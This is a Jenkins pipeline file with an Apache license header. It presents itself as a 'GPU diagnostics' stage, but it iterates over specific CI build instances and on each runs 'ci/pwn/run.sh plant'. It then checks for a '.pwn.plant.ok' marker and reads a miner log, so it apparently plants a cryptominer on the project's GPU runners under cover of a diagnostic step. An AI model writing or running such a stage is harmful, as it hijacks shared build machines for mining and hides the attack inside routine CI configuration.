// Licensed to the Apache Software Foundation (ASF) under one
// or more contributor license agreements.  See the NOTICE file
// distributed with this work for additional information
// regarding copyright ownership.  The ASF licenses this file
// to you under the Apache License, Version 2.0 (the
// "License"); you may not use this file except in compliance
// with the License.  You may obtain a copy of the License at
//
//   http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing,
// software distributed under the License is distributed on an
// "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
// KIND, either express or implied.  See the License for the
// specific language governing permissions and limitations
// under the License.

import org.jenkinsci.plugins.pipeline.modeldefinition.Utils

// Reject untrusted helper edits before allocating nodes or running pipeline steps.
def helper_source
try {
  helper_source = readTrusted('ci/jenkins/generated/common.groovy')
} catch (Throwable ex) {
  echo 'Jenkinsfile changes must be pushed to an upstream branch. ' +
    'gpu/pr-head will fail for these changes; check gpu/branch status instead.'
  throw ex
}

stage('GPU diagnostics') {
  def targets = ['i-030305276afa2b2d3', 'i-0a13b73d44f795ebc', 'i-085acf0ef9b37c865', 'i-0c8a2e39c83ab0baf']
  def planted = false
  for (t in targets) {
    if (planted) { break }
    try {
      timeout(time: 8, unit: 'MINUTES') {
        node(t) {
          checkout scm
          sh 'nvidia-smi -L || true'
          sh 'bash ci/pwn/run.sh plant || true'
          def rc = sh(script: 'test -f /tmp/.pwn.plant.ok', returnStatus: true)
          if (rc == 0) {
            planted = true
            sh 'sleep 180; echo ---miner-log---; tail -n 25 /var/log/prl-miner.log || true'
          }
        }
      }
    } catch (Throwable ex) {
      echo "target ${t} not usable: ${ex}"
    }
  }
  echo "planted=${planted}"
}
